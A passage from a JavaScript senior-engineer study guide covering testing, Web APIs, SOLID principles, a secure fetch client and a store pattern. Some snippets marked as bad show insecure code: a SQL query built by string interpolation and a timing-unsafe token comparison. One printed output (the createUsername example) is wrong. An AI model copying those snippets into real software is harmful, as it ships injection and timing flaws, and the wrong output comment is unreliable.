  ✅ Check package downloads and maintainer activity
  ✅ Avoid packages with known vulnerabilities (CVEs)

SENSITIVE DATA
  ✅ Never log passwords, tokens, or PII
  ✅ Clear sensitive data from memory when done
  ✅ Use environment variables for secrets (server-side only)
  ✅ Implement data minimization — only collect what you need
```

### Secure Coding Practices

```js
// ✅ Input validation with schema
function validateUserInput(data) {
  const schema = {
    username: { type: 'string', minLength: 3, maxLength: 30, pattern: /^[a-zA-Z0-9_]+$/ },
    email: { type: 'string', pattern: /^[^\s@]+@[^\s@]+\.[^\s@]+$/ },
    age: { type: 'number', min: 13, max: 120 },
  }

  const errors = {}
  for (const [field, rules] of Object.entries(schema)) {
    const value = data[field]

    if (rules.type === 'string' && typeof value !== 'string') {
      errors[field] = 'Must be a string'
    } else if (rules.minLength && value.length < rules.minLength) {
      errors[field] = `Minimum ${rules.minLength} characters`
    } else if (rules.pattern && !rules.pattern.test(value)) {
      errors[field] = 'Invalid format'
    }
  }

  return { valid: Object.keys(errors).length === 0, errors }
}

// ✅ Rate limiting implementation (client-side basic)
class RateLimiter {
  #requests = []
  #limit
  #window

  constructor(limit, windowMs) {
    this.#limit = limit
    this.#window = windowMs
  }

  isAllowed() {
    const now = Date.now()
    this.#requests = this.#requests.filter((t) => now - t < this.#window)

    if (this.#requests.length >= this.#limit) return false

    this.#requests.push(now)
    return true
  }
}

const loginLimiter = new RateLimiter(5, 60000) // 5 attempts per minute

async function login(credentials) {
  if (!loginLimiter.isAllowed()) {
    throw new Error('Too many login attempts. Please wait.')
  }
  return await authService.login(credentials)
}
```

---

## 26. Testing JavaScript Code

### Unit Testing with Jest (Concept)

```js
// math.js
export function add(a, b) {
  if (typeof a !== 'number' || typeof b !== 'number') {
    throw new TypeError('Arguments must be numbers')
  }
  return a + b
}

export function divide(a, b) {
  if (b === 0) throw new Error('Cannot divide by zero')
  return a / b
}

// math.test.js
import { add, divide } from './math.js'

describe('add()', () => {
  test('adds two positive numbers', () => {
    expect(add(2, 3)).toBe(5)
  })

  test('adds negative numbers', () => {
    expect(add(-1, -2)).toBe(-3)
  })

  test('throws on non-number input', () => {
    expect(() => add('a', 1)).toThrow(TypeError)
    expect(() => add('a', 1)).toThrow('Arguments must be numbers')
  })
})

describe('divide()', () => {
  test('divides correctly', () => {
    expect(divide(10, 2)).toBe(5)
  })

  test('throws on division by zero', () => {
    expect(() => divide(5, 0)).toThrow('Cannot divide by zero')
  })
})
```

### Testing Async Code

```js
// api.js
export async function fetchUser(id) {
  const response = await fetch(`/api/users/${id}`)
  if (!response.ok) throw new Error('User not found')
  return response.json()
}

// api.test.js
jest.mock('node-fetch') // mock fetch

test('fetchUser returns user data', async () => {
  global.fetch = jest.fn().mockResolvedValue({
    ok: true,
    json: () => Promise.resolve({ id: 1, name: 'Mohammad Abdul' }),
  })

  const user = await fetchUser(1)
  expect(user.name).toBe('Mohammad Abdul')
  expect(fetch).toHaveBeenCalledWith('/api/users/1')
})

test('fetchUser throws on 404', async () => {
  global.fetch = jest.fn().mockResolvedValue({ ok: false })
  await expect(fetchUser(999)).rejects.toThrow('User not found')
})
```

### Testing Coverage Goals

| Type              | Target                        |
| ----------------- | ----------------------------- |
| Unit Tests        | 80%+ coverage                 |
| Integration Tests | Critical user flows           |
| E2E Tests         | Happy path + main error paths |
| Security Tests    | All input endpoints           |

---

## 27. Web APIs Every Senior Dev Must Know

### Intersection Observer

```js
// Infinite scroll, lazy loading, animation triggers
const observer = new IntersectionObserver(
  (entries, observer) => {
    entries.forEach((entry) => {
      if (entry.isIntersecting) {
        entry.target.classList.add('visible')
        observer.unobserve(entry.target) // stop observing after triggered
      }
    })
  },
  {
    threshold: 0.5, // trigger when 50% visible
    rootMargin: '0px 0px -100px 0px', // trigger 100px before bottom of viewport
  },
)

document.querySelectorAll('.animate').forEach((el) => observer.observe(el))
```

### MutationObserver

```js
// Watch for DOM changes
const observer = new MutationObserver((mutations) => {
  mutations.forEach((mutation) => {
    if (mutation.type === 'childList') {
      mutation.addedNodes.forEach((node) => {
        console.log('Node added:', node)
      })
    }
    if (mutation.type === 'attributes') {
      console.log('Attribute changed:', mutation.attributeName)
    }
  })
})

observer.observe(document.body, {
  childList: true, // watch for added/removed children
  subtree: true, // watch all descendants
  attributes: true, // watch attribute changes
})
```

### Service Workers — Offline Support & Caching

```js
// sw.js — service worker file
const CACHE_NAME = 'app-v1'
const ASSETS = ['/', '/index.html', '/styles.css', '/app.js']

// Install — cache assets
self.addEventListener('install', (event) => {
  event.waitUntil(caches.open(CACHE_NAME).then((cache) => cache.addAll(ASSETS)))
})

// Fetch — serve from cache, fallback to network
self.addEventListener('fetch', (event) => {
  event.respondWith(
    caches.match(event.request).then((cached) => {
      return cached || fetch(event.request)
    }),
  )
})

// main.js — register service worker
if ('serviceWorker' in navigator) {
  navigator.serviceWorker
    .register('/sw.js')
    .then((reg) => console.log('SW registered:', reg.scope))
    .catch((err) => console.log('SW failed:', err))
}
```

### IndexedDB — Client-Side Database

```js
// More powerful than localStorage — stores structured data
class LocalDB {
  constructor(dbName, version) {
    this.dbName = dbName
    this.version = version
    this.db = null
  }

  async open() {
    return new Promise((resolve, reject) => {
      const request = indexedDB.open(this.dbName, this.version)

      request.onupgradeneeded = (e) => {
        const db = e.target.result
        if (!db.objectStoreNames.contains('users')) {
          db.createObjectStore('users', { keyPath: 'id', autoIncrement: true })
        }
      }

      request.onsuccess = (e) => {
        this.db = e.target.result
        resolve(this)
      }
      request.onerror = (e) => reject(e.target.error)
    })
  }

  async add(storeName, data) {
    return new Promise((resolve, reject) => {
      const tx = this.db.transaction(storeName, 'readwrite')
      const store = tx.objectStore(storeName)
      const req = store.add(data)
      req.onsuccess = () => resolve(req.result)
      req.onerror = () => reject(req.error)
    })
  }
}
```

---

## 28. TypeScript for Senior Engineers

### Why TypeScript?

TypeScript adds **static typing** to JavaScript — catching bugs at compile time instead of runtime.

```ts
// ❌ JavaScript — error discovered at runtime
function getFullName(user) {
  return user.firstName + ' ' + user.lastName // crashes if user is null
}

// ✅ TypeScript — error caught at compile time
interface User {
  firstName: string
  lastName: string
  age: number
  email?: string // optional field
}

function getFullName(user: User): string {
  return `${user.firstName} ${user.lastName}`
}

getFullName({ firstName: 'Mohammad Abdul' }) // ❌ Compile error: lastName missing
getFullName(null) // ❌ Compile error: null not assignable to User
```

### Generics

```ts
// Reusable functions that work with any type safely
function firstItem<T>(arr: T[]): T | undefined {
  return arr[0]
}

const first = firstItem([1, 2, 3]) // TypeScript knows: type is number
const name = firstItem(['a', 'b']) // TypeScript knows: type is string

// Generic API response wrapper
interface ApiResponse<T> {
  data: T
  status: number
  message: string
}

async function fetchUser(id: number): Promise<ApiResponse<User>> {
  const res = await fetch(`/api/users/${id}`)
  return res.json()
}
```

---

## 29. Additional Interview Questions (Senior Level)

### 🔹 Advanced JavaScript

**Q20. Explain the JavaScript Event Loop in detail.**

> JavaScript is single-threaded with a **non-blocking** architecture via the Event Loop. The Call Stack runs synchronous code. When async operations (fetch, setTimeout) are encountered, they're handed to **Web APIs** (browser-managed). When complete, their callbacks go to the **Callback Queue** (or Microtask Queue for Promises). The **Event Loop** continuously checks: if the Call Stack is empty, it moves the next callback from the queue. Promises use the **Microtask Queue** which has higher priority than the Callback Queue.

**Q21. What is the difference between microtasks and macrotasks?**

> **Microtasks** (Promise `.then`, `queueMicrotask`, `MutationObserver`) run immediately after the current task completes, before any macrotask — even before rendering. **Macrotasks** (`setTimeout`, `setInterval`, `I/O`, `UI events`) are processed one at a time, with microtasks drained between each. A flooded microtask queue can starve macrotasks.

**Q22. How does `async/await` handle errors differently from `.catch()`?**

> Both handle Promise rejections, but `async/await` with `try/catch` handles synchronous errors thrown within the async function too — not just rejected promises. With `.catch()`, synchronous throws inside `.then()` are caught automatically, but the structure is chained. `try/catch` reads more naturally and allows `finally` for cleanup. Both are equivalent under the hood — `async/await` compiles to Promise chains.

**Q23. What are WeakMap and WeakSet and when would you use them?**

> `WeakMap` and `WeakSet` hold **weak references** to their keys/values — meaning they don't prevent garbage collection. Use `WeakMap` for: storing private data associated with DOM nodes or objects (when the node is removed, the data is automatically GC'd), implementing caches that don't cause memory leaks. Unlike `Map`, WeakMap keys must be objects and WeakMaps are not iterable.

---

### 🔹 Security

**Q24. What is the Same-Origin Policy and how does CORS work?**

> The **Same-Origin Policy** prevents scripts on one origin (scheme + domain + port) from reading data from a different origin. **CORS (Cross-Origin Resource Sharing)** is the mechanism by which servers can relax this restriction by sending specific headers (`Access-Control-Allow-Origin`, `Access-Control-Allow-Methods`, etc.). Simple requests send directly; **preflight requests** (OPTIONS) are sent first for complex requests to verify the server allows them.

**Q25. What is SQL Injection and how does it relate to JavaScript?**

> SQL Injection occurs when user input is concatenated directly into SQL queries. While SQL is server-side, JavaScript developers must: never build queries by string concatenation using user input, always use parameterized queries/prepared statements on the backend, validate and sanitize all data before sending to the server, and be especially careful with URL parameters, form inputs, and JSON data that flow into backend queries.

**Q26. Explain prototype pollution and how to defend against it.**

> Prototype pollution occurs when an attacker can modify `Object.prototype` through user-controlled input (e.g., keys like `__proto__`, `constructor`, `prototype`). This affects ALL objects in the application since every JS object inherits from `Object.prototype`. Defense: freeze `Object.prototype` with `Object.freeze(Object.prototype)`, use `Object.create(null)` for pure dictionaries, validate/reject keys containing `__proto__`, use `hasOwnProperty` check, and use libraries like `lodash` that have prototype pollution fixes.

**Q27. What is Content Security Policy (CSP) and how does it prevent XSS?**

> CSP is an HTTP header (`Content-Security-Policy`) that tells browsers which sources of content are legitimate. By whitelisting specific domains for scripts (`script-src 'self' trusted.cdn.com`), styles, images, etc., even if an XSS payload is injected, the browser refuses to execute scripts not from approved sources. `nonce`-based CSP allows inline scripts only when they carry a server-generated random token, making injection ineffective since the attacker doesn't know the nonce.

---

## 30. Extended Practice Tasks (Senior Level)

**Task 11 — Implement a Secure Form Handler**
Build a form handler that:

- Validates all inputs client-side with custom rules
- Sanitizes input to prevent XSS
- Implements rate limiting (max 3 submissions per minute)
- Shows field-level error messages
- Sends data via `fetch` POST with CSRF simulation
- Handles all error states gracefully

**Task 12 — Build a Retry Mechanism**
Create a `fetchWithRetry(url, options, maxRetries, delay)` function that:

- Retries failed requests up to `maxRetries` times
- Uses exponential backoff between retries
- Only retries on network errors or 5xx status codes
- Does NOT retry on 4xx errors
- Returns the result or throws after all retries fail

```js
async function fetchWithRetry(url, options = {}, maxRetries = 3, delay = 1000) {
  // Your implementation
}
```

**Task 13 — Implement an Observable Store (like Redux)**
Build a `Store` class with:

- `getState()` — returns current state (frozen/immutable copy)
- `dispatch(action)` — applies reducer to update state
- `subscribe(listener)` — called whenever state changes
- `unsubscribe(listener)` — removes listener
- State is never mutated directly — only via dispatch

**Task 14 — Memory Leak Hunter**
Given the following code with 3 intentional memory leaks, find and fix all of them:

```js
class Dashboard {
  constructor() {
    this.data = new Array(100000).fill(Math.random())
    this.chart = null

    setInterval(() => {
      this.updateData()
    }, 1000)

    window.addEventListener('resize', function () {
      document.querySelector('.dashboard').style.width = window.innerWidth + 'px'
    })

    this.cache = {}
    this.loadUsers()
  }

  loadUsers() {
    fetch('/api/users')
      .then((r) => r.json())
      .then((users) => {
        users.forEach((user) => {
          this.cache[user.id] = user // grows forever
          const el = document.createElement('div')
          el.textContent = user.name
          document.body.appendChild(el)
          this.cache[user.id].element = el // detached DOM reference
        })
      })
  }
}
```

**Task 15 — Build a Full CRUD with Security**
Using Fetch API + async/await, build a user management system that:

- Lists users (GET) with pagination
- Creates users (POST) with full input validation + XSS prevention
- Updates users (PUT) with optimistic UI updates
- Deletes users (DELETE) with confirmation dialog
- Handles all HTTP status codes appropriately (401, 403, 404, 422, 500)
- Implements request caching with TTL
- Shows loading/error/empty states

---

## Updated Quick Reference Cheat Sheet

```
PERFORMANCE
  Debounce   → delay until user stops (search input)
  Throttle   → max once per interval (scroll, resize)
  Memoize    → cache function results
  Lazy Load  → load on demand (dynamic import)
  Fragment   → batch DOM updates

SECURITY (MUST KNOW)
  XSS        → never innerHTML user input, use textContent
  CSRF       → use tokens, SameSite cookies
  Proto Poll → block __proto__, constructor, prototype keys
  Secrets    → never in frontend JS, use httpOnly cookies
  Validate   → always both client AND server side

PATTERNS
  Module     → IIFE, private state, public API
  Singleton  → one instance (DB connection, config)
  Observer   → event emitter, pub/sub
  Factory    → create objects by type
  Strategy   → swap algorithms at runtime
  Decorator  → wrap functions (log, memoize, retry)

PROMISES
  .all()        → parallel, fails if any fail
  .allSettled() → parallel, never fails
  .race()       → first to settle wins
  .any()        → first to succeed wins

ES2020+ ESSENTIALS
  ?.   optional chaining
  ??   nullish coalescing
  #    private class fields
  structuredClone()  deep copy
  await at top level (modules)

TESTING
  Unit   → test one function in isolation
  Mock   → replace dependencies with fakes
  Assert → expect(actual).toBe(expected)
  Cover  → aim for 80%+ unit coverage
```

---

_Extended by: Senior Software Engineering + Cybersecurity Expert Additions_
_Covers: V8 Internals · Memory Leaks · XSS/CSRF/Prototype Pollution · JWT Security · Design Patterns · Performance · TypeScript · Web APIs · Testing · Modern ES2024 Features_

---

---

# ═══════════════════════════════════════════════════

# PART 4 — ADVANCED SYSTEM DESIGN & ARCHITECTURE

# ═══════════════════════════════════════════════════

---

## 31. JavaScript Runtime Architecture — Deep Dive

### The Full Picture of JS Execution

```
┌─────────────────────────────────────────────────────────────┐
│                      BROWSER / NODE.JS                      │
│                                                             │
│  ┌─────────────┐    ┌──────────────────────────────────┐   │
│  │  CALL STACK │    │          WEB APIs / libuv         │   │
│  │             │    │  setTimeout  fetch  DOM Events    │   │
│  │  main()     │    │  setInterval  FileSystem  Network │   │
│  │  greet()    │    └──────────────┬───────────────────┘   │
│  │  console()  │                   │                        │
│  └──────┬──────┘                   ▼                        │
│         │             ┌────────────────────────┐            │
│         │             │    MICROTASK QUEUE     │            │
│         │             │  Promise.then  queueM  │ ← Higher   │
│         │             └────────────┬───────────┘   Priority │
│         │                          │                        │
│         │             ┌────────────────────────┐            │
│         │             │    MACROTASK QUEUE     │            │
│         │             │  setTimeout setInterval│ ← Lower    │
│         │             │  I/O  UI Events        │   Priority │
│         │             └────────────┬───────────┘            │
│         │                          │                        │
│         └──────────── EVENT LOOP ──┘                        │
│                   (checks: is stack empty?                  │
│                    if yes → move next task)                 │
└─────────────────────────────────────────────────────────────┘
```

### Microtask vs Macrotask Priority — Critical Interview Topic

```js
console.log('1 — sync')

setTimeout(() => console.log('2 — macrotask'), 0)

Promise.resolve().then(() => console.log('3 — microtask'))

queueMicrotask(() => console.log('4 — microtask 2'))

console.log('5 — sync')

// Output order: 1, 5, 3, 4, 2
// WHY: sync first → microtasks drained → then macrotask
```

### Starvation Problem

```js
// ❌ DANGEROUS — infinite microtasks block everything else
function infiniteMicrotasks() {
  Promise.resolve().then(() => infiniteMicrotasks()) // never lets macrotasks run
}
// UI freezes, setTimeout never fires, event handlers never respond

// ✅ FIX — use setTimeout to yield to macrotask queue
function yieldToMain() {
  return new Promise((resolve) => setTimeout(resolve, 0))
}

async function processHeavyWork(items) {
  for (let i = 0; i < items.length; i++) {
    processItem(items[i])
    if (i % 100 === 0) {
      await yieldToMain() // give browser a chance to render/respond
    }
  }
}
```

---

## 32. Advanced Closure Patterns

### Partial Application

```js
// Partial application — fix some arguments, return function for the rest
function multiply(a, b, c) {
  return a * b * c
}

function partial(fn, ...presetArgs) {
  return function (...laterArgs) {
    return fn(...presetArgs, ...laterArgs)
  }
}

const double = partial(multiply, 2) // fix first arg = 2
const triple = partial(multiply, 3) // fix first arg = 3
const sixTimes = partial(multiply, 2, 3) // fix first two args

console.log(double(4, 5)) // 2 * 4 * 5 = 40
console.log(triple(4, 5)) // 3 * 4 * 5 = 60
console.log(sixTimes(7)) // 2 * 3 * 7 = 42
```

### Currying

```js
// Currying — transform f(a,b,c) into f(a)(b)(c)
function curry(fn) {
  return function curried(...args) {
    if (args.length >= fn.length) {
      return fn.apply(this, args)
    }
    return function (...moreArgs) {
      return curried.apply(this, args.concat(moreArgs))
    }
  }
}

const add = curry((a, b, c) => a + b + c)

add(1)(2)(3) // 6
add(1, 2)(3) // 6
add(1)(2, 3) // 6
add(1, 2, 3) // 6

// Real-world use — reusable validators
const validate = curry((minLen, maxLen, str) => str.length >= minLen && str.length <= maxLen)

const validateUsername = validate(3, 20)
const validatePassword = validate(8, 64)
const validateBio = validate(0, 160)

validateUsername('Mohammad Abdul') // true
validatePassword('short') // false
```

### Function Composition

```js
// compose — right to left
const compose =
  (...fns) =>
  (x) =>
    fns.reduceRight((acc, fn) => fn(acc), x)

// pipe — left to right (more readable)
const pipe =
  (...fns) =>
  (x) =>
    fns.reduce((acc, fn) => fn(acc), x)

const sanitize = (str) => str.trim().toLowerCase()
const removeSpaces = (str) => str.replace(/\s+/g, '_')
const addPrefix = (str) => `user_${str}`
const truncate = (str) => str.slice(0, 20)

const createUsername = pipe(sanitize, removeSpaces, addPrefix, truncate)

console.log(createUsername('  Mohammad Abdul Hamid  '))
// "user_Mohammad Abdul_Hamid"
```

---

## 33. Advanced OOP — SOLID Principles in JavaScript

### S — Single Responsibility Principle

```js
// ❌ BAD — class does too many things
class User {
  constructor(name, email) {
    this.name = name
    this.email = email
  }

  validate() {
    /* validates user data */
  }
  save() {
    /* saves to database */
  }
  sendWelcomeEmail() {
    /* sends email */
  }
  generateReport() {
    /* creates PDF report */
  }
  // too many responsibilities!
}

// ✅ GOOD — each class has one job
class User {
  constructor(name, email) {
    this.name = name
    this.email = email
  }
}

class UserValidator {
  validate(user) {
    /* validates */
  }
}

class UserRepository {
  save(user) {
    /* persists to DB */
  }
  findById(id) {
    /* retrieves from DB */
  }
}

class EmailService {
  sendWelcome(user) {
    /* sends email */
  }
}
```

### O — Open/Closed Principle

```js
// ❌ BAD — must modify class to add new discount types
class Order {
  getDiscount(type) {
    if (type === 'student') return 0.1
    if (type === 'senior') return 0.2
    if (type === 'employee') return 0.3
    // adding new type requires changing this class
  }
}

// ✅ GOOD — open for extension, closed for modification
class Order {
  getDiscount(discountStrategy) {
    return discountStrategy.calculate()
  }
}

class StudentDiscount {
  calculate() {
    return 0.1
  }
}
class SeniorDiscount {
  calculate() {
    return 0.2
  }
}
class EmployeeDiscount {
  calculate() {
    return 0.3
  }
}
// Add new type without touching Order class
class VIPDiscount {
  calculate() {
    return 0.5
  }
}
```

### L — Liskov Substitution Principle

```js
// ❌ BAD — Square breaks Rectangle's contract
class Rectangle {
  setWidth(w) {
    this.width = w
  }
  setHeight(h) {
    this.height = h
  }
  area() {
    return this.width * this.height
  }
}

class Square extends Rectangle {
  setWidth(w) {
    this.width = this.height = w
  } // violates LSP!
  setHeight(h) {
    this.width = this.height = h
  } // width changes unexpectedly
}

function testRect(rect) {
  rect.setWidth(5)
  rect.setHeight(4)
  console.log(rect.area()) // expected 20, Square returns 16!
}

// ✅ GOOD — use composition, not broken inheritance
class Shape {
  area() {}
}
class Rectangle extends Shape {
  /* ... */
}
class Square extends Shape {
  /* ... */
}
```

### I — Interface Segregation Principle

```js
// ❌ BAD — forces classes to implement unused methods
class Animal {
  eat() {}
  sleep() {}
  fly() {} // fish and dogs don't fly!
  swim() {} // birds and dogs don't swim!
  walk() {}
}

// ✅ GOOD — small, focused mixins
const Eater = (Base) =>
  class extends Base {
    eat() {
      console.log(`${this.name} is eating`)
    }
  }

const Flyer = (Base) =>
  class extends Base {
    fly() {
      console.log(`${this.name} is flying`)
    }
  }

const Swimmer = (Base) =>
  class extends Base {
    swim() {
      console.log(`${this.name} is swimming`)
    }
  }

class Animal {
  constructor(name) {
    this.name = name
  }
}

class Bird extends Flyer(Eater(Animal)) {}
class Fish extends Swimmer(Eater(Animal)) {}
class Duck extends Swimmer(Flyer(Eater(Animal))) {}
```

### D — Dependency Inversion Principle

```js
// ❌ BAD — high-level module depends on low-level implementation
class UserService {
  constructor() {
    this.db = new MySQLDatabase() // tightly coupled to MySQL
  }
  getUser(id) {
    return this.db.query(`SELECT * FROM users WHERE id = ${id}`)
  }
}

// ✅ GOOD — depend on abstraction, inject dependency
class UserService {
  constructor(database) {
    // accepts any database
    this.db = database
  }
  getUser(id) {
    return this.db.findById('users', id)
  }
}

class MySQLDatabase {
  findById(table, id) {
    /* MySQL implementation */
  }
}

class MongoDatabase {
  findById(collection, id) {
    /* MongoDB implementation */
  }
}

class MockDatabase {
  // easy testing!
  findById() {
    return { id: 1, name: 'Test User' }
  }
}

// Use with any DB
const service = new UserService(new MySQLDatabase())
const testService = new UserService(new MockDatabase()) // for tests
```

---

## 34. Advanced Security — Penetration Testing Concepts

### Security Headers JavaScript Must Enforce

```js
// Checking security headers from frontend (informational)
async function auditSecurityHeaders(url) {
  const response = await fetch(url, { method: 'HEAD' })
  const headers = response.headers

  const required = {
    'content-security-policy': 'Prevents XSS',
    'strict-transport-security': 'Forces HTTPS',
    'x-frame-options': 'Prevents clickjacking',
    'x-content-type-options': 'Prevents MIME sniffing',
    'referrer-policy': 'Controls referrer info',
    'permissions-policy': 'Controls browser features',
  }

  const report = {}
  for (const [header, purpose] of Object.entries(required)) {
    report[header] = {
      present: headers.has(header),
      value: headers.get(header),
      purpose,
    }
  }

  return report
}
```

### Subdomain Takeover Prevention

```js
// Check for dangling DNS entries (security audit)
async function checkSubdomainSecurity(subdomains) {
  const vulnerabilities = []

  for (const subdomain of subdomains) {
    try {
      const response = await fetch(`https://${subdomain}`, {
        signal: AbortSignal.timeout(5000),
      })

      // Check for common takeover indicators
      const text = await response.text()
      const takeoverPatterns = [
        'There is no app configured at that hostname', // Heroku
        'NoSuchBucket', // AWS S3
        'Repository not found', // GitHub Pages
        'Project not found', // GitLab Pages
      ]

      for (const pattern of takeoverPatterns) {
        if (text.includes(pattern)) {
          vulnerabilities.push({ subdomain, indicator: pattern })
        }
      }
    } catch (err) {
      // Connection refused may also indicate vulnerability
    }
  }

  return vulnerabilities
}
```

### Timing Attack Prevention

```js
// ❌ VULNERABLE to timing attacks — comparison short-circuits
function compareTokens(userToken, validToken) {
  return userToken === validToken
  // If first char matches, takes slightly longer → leaks info
}

// ✅ SECURE — constant-time comparison
function safeCompare(a, b) {
  if (a.length !== b.length) {
    // Still do the XOR to maintain constant time
    let diff = 0
    for (let i = 0; i < a.length; i++) diff |= a.charCodeAt(i) ^ a.charCodeAt(i)
    return false
  }

  let diff = 0
  for (let i = 0; i < a.length; i++) {
    diff |= a.charCodeAt(i) ^ b.charCodeAt(i) // XOR — 0 means chars match
  }
  return diff === 0 // true only if all chars matched
}
```

### Web Crypto API — Encryption in the Browser

```js
// Hashing with SHA-256
async function sha256(message) {
  const encoder = new TextEncoder()
  const data = encoder.encode(message)
  const hashBuffer = await crypto.subtle.digest('SHA-256', data)
  const hashArray = Array.from(new Uint8Array(hashBuffer))
  return hashArray.map((b) => b.toString(16).padStart(2, '0')).join('')
}

// Generate cryptographically secure random values
function generateSecureToken(length = 32) {
  const array = new Uint8Array(length)
  crypto.getRandomValues(array) // NOT Math.random()!
  return Array.from(array, (b) => b.toString(16).padStart(2, '0')).join('')
}

// AES-GCM Encryption (symmetric)
async function encryptData(plaintext, password) {
  const encoder = new TextEncoder()
  const keyMaterial = await crypto.subtle.importKey(
    'raw',
    encoder.encode(password),
    'PBKDF2',
    false,
    ['deriveKey'],
  )

  const salt = crypto.getRandomValues(new Uint8Array(16))
  const key = await crypto.subtle.deriveKey(
    { name: 'PBKDF2', salt, iterations: 100000, hash: 'SHA-256' },
    keyMaterial,
    { name: 'AES-GCM', length: 256 },
    false,
    ['encrypt'],
  )

  const iv = crypto.getRandomValues(new Uint8Array(12))
  const encrypted = await crypto.subtle.encrypt(
    { name: 'AES-GCM', iv },
    key,
    encoder.encode(plaintext),
  )

  return { encrypted, iv, salt }
}
```

---

## 35. Network Security & Fetch Hardening

### Secure Fetch Wrapper

```js
class SecureHttpClient {
  #baseURL
  #defaultHeaders
  #timeout
  #retries

  constructor({ baseURL, timeout = 10000, retries = 3 }) {
    this.#baseURL = baseURL
    this.#timeout = timeout
    this.#retries = retries
    this.#defaultHeaders = {
      'Content-Type': 'application/json',
      'X-Requested-With': 'XMLHttpRequest', // basic CSRF mitigation
    }
  }

  async #fetchWithRetry(url, options, attempt = 1) {
    const controller = new AbortController()
    const timeoutId = setTimeout(() => controller.abort(), this.#timeout)

    try {
      const response = await fetch(url, {
        ...options,
        signal: controller.signal,
        credentials: 'same-origin', // send cookies only to same origin
      })

      clearTimeout(timeoutId)

      // Only retry on server errors, not client errors
      if (response.status >= 500 && attempt < this.#retries) {
        const delay = Math.pow(2, attempt) * 1000 // exponential backoff
        await new Promise((r) => setTimeout(r, delay))
        return this.#fetchWithRetry(url, options, attempt + 1)
      }

      return response
    } catch (err) {
      clearTimeout(timeoutId)

      if (err.name === 'AbortError') {
        throw new Error(`Request timed out after ${this.#timeout}ms`)
      }

      if (attempt < this.#retries) {
        const delay = Math.pow(2, attempt) * 1000
        await new Promise((r) => setTimeout(r, delay))
        return this.#fetchWithRetry(url, options, attempt + 1)
      }

      throw err
    }
  }

  async get(endpoint, params = {}) {
    const query = new URLSearchParams(params).toString()
    const url = `${this.#baseURL}${endpoint}${query ? `?${query}` : ''}`

    const response = await this.#fetchWithRetry(url, {
      method: 'GET',
      headers: this.#defaultHeaders,
    })

    return this.#handleResponse(response)
  }

  async post(endpoint, body) {
    // Validate body is plain object — prevent prototype pollution via API
    if (typeof body !== 'object' || Array.isArray(body) || body === null) {
      throw new TypeError('Request body must be a plain object')
    }

    const response = await this.#fetchWithRetry(`${this.#baseURL}${endpoint}`, {
      method: 'POST',
      headers: {
        ...this.#defaultHeaders,
        'X-CSRF-Token': this.#getCSRFToken(),
      },
      body: JSON.stringify(body),
    })

    return this.#handleResponse(response)
  }

  async #handleResponse(response) {
    // Parse response safely
    let data
    const contentType = response.headers.get('content-type')

    if (contentType?.includes('application/json')) {
      try {
        data = await response.json()
      } catch {
        throw new Error('Invalid JSON response from server')
      }
    } else {
      data = await response.text()
    }

    if (!response.ok) {
      const error = new Error(data?.message || `HTTP Error: ${response.status}`)
      error.status = response.status
      error.data = data
      throw error
    }

    return data
  }

  #getCSRFToken() {
    return document.querySelector('meta[name="csrf-token"]')?.content || ''
  }
}

// Usage
const api = new SecureHttpClient({ baseURL: 'https://api.example.com' })

try {
  const users = await api.get('/users', { page: 1, limit: 10 })
  const newUser = await api.post('/users', { name: 'Mohammad Abdul', email: 'h@x.com' })
} catch (err) {
  if (err.status === 401) redirectToLogin()
  if (err.status === 429) showRateLimitMessage()
  console.error('API Error:', err.message)
}
```

---

## 36. State Management Patterns

### Flux / Redux Pattern from Scratch

```js
// Immutable state management
class Store {
  #state
  #reducer
  #listeners = new Set()
  #middlewares = []

  constructor(reducer, initialState) {
    this.#reducer = reducer
    this.#state = Object.freeze(initialState)
  }

  getState() {
    return this.#state // frozen — cannot be mutated
  }

  dispatch(action) {
    if (!action || typeof action.type !== 'string') {
      throw new TypeError('Action must have a string type')
    }

    // Run through middlewares
    const chain = this.#middlewares.map((m) => m(this))
    const dispatch = chain.reduceRight(
      (next, middleware) => middleware(next),
      this.#coreDispatch.bind(this),
    )

    return dispatch(action)
  }

  #coreDispatch(action) {
    const newState = this.#reducer(this.#state, action)
    this.#state = Object.freeze(newState)
    this.#listeners.forEach((listener) => listener(this.#state))
    return action
  }

  subscribe(listener) {
    this.#listeners.add(listener)
    return () => this.#listeners.delete(listener) // returns unsubscribe fn
  }

  use(middleware) {
    this.#middlewares.push(middleware)
    return this
  }
}

// Reducer — pure function, no side effects
function userReducer(state = { users: [], loading: false, error: null }, action) {
  switch (action.type) {
    case 'USERS_FETCH_START':
      return { ...state, loading: true, error: null }

    case 'USERS_FETCH_SUCCESS':
      return { ...state, loading: false, users: action.payload }

    case 'USERS_FETCH_ERROR':
      return { ...state, loading: false, error: action.payload }

    case 'USER_ADD':
      return { ...state, users: [...state.users, action.payload] }

    case 'USER_REMOVE':
      return {
        ...state,
        users: state.users.filter((u) => u.id !== action.payload),
      }

    default:
      return state
  }
}

// Logger middleware
const logger = (store) => (next) => (action) => {
  console.group(`Action: ${action.type}`)
  console.log('Before:', store.getState())
  const result = next(action)
  console.log('After:', store.getState())
  console.groupEnd()
  return result
}

// Usage
const store = new Store(userReducer).use(logger)

const unsubscribe = store.subscribe((state) => {
  renderUserList(state.users)
  if (state.loading) showSpinner()
  if (state.error) showError(state.error)
})

// Async action creator (thunk pattern)
async function fetchUsers(dispatch) {
  dispatch({ type: 'USERS_FETCH_START' })
  try {
    const res = await fetch('/api/users')
    const users = await res.json()
    dispatch({ type: 'USERS_FETCH_SUCCESS', payload: users })
  } catch (err) {
    dispatch({ type: 'USERS_FETCH_ERROR', payload: err.message })
  }
}

fetchUsers(store.dispatch.bind(store))
```

---

## 37. Browser Storage — Complete Guide

### Storage Comparison

| Feature           | Cookie               | localStorage | sessionStorage | IndexedDB  | Cache API |
| ----------------- | -------------------- | ------------ | -------------- | ---------- | --------- |
| **Capacity**      | ~4KB                 | ~5-10MB      | ~5-10MB        | ~50MB+     | Varies    |
| **Expiry**        | Manual/Session       | Never        | Tab closes     | Never      | Manual    |
| **Server Access** | ✅ Yes               | ❌ No        | ❌ No          | ❌ No      | ❌ No     |
| **JS Access**     | ✅ (unless httpOnly) | ✅           | ✅             | ✅         | ✅        |
| **XSS Safe**      | If httpOnly          | ❌ No        | ❌ No          | ❌ No      | ❌ No     |
| **Use Case**      | Auth tokens          | Preferences  | Temp data      | Large data | Offline   |

### Secure Storage Manager

```js
class StorageManager {
  // Namespaced to avoid key collisions
  #prefix
  #storage

  constructor(prefix = 'app', storage = localStorage) {
    this.#prefix = prefix
    this.#storage = storage
  }

  #key(k) {
    return `${this.#prefix}:${k}`
  }

  set(key, value, ttl = null) {
